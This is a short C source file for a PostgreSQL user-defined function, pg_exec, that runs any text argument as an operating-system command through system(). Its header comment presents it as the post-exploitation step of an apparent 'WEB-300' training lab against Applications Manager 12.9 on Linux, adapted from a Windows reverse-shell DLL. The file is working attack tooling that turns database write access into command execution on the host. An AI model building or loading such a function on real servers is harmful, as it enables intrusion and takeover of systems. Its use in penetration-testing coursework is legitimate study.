/*
 * Linux/PostgreSQL UDF used for the WEB-300 large-object post-exploitation
 * step against the genuine Applications Manager 12.9 Linux installation.
 *
 * The original chapter uses rev_shell.dll and a VBS script on Windows.
 * This shared object keeps the same technique but is built for the bundled
 * PostgreSQL 9.2.4 server in the Linux product.
 */
#include "postgres.h"
#include "fmgr.h"
#include "utils/builtins.h"

#include <stdlib.h>

PG_MODULE_MAGIC;

PG_FUNCTION_INFO_V1(pg_exec);

Datum
pg_exec(PG_FUNCTION_ARGS)
{
    char *command = text_to_cstring(PG_GETARG_TEXT_PP(0));
    int rc;

    rc = system(command);
    PG_RETURN_INT32(rc);
}
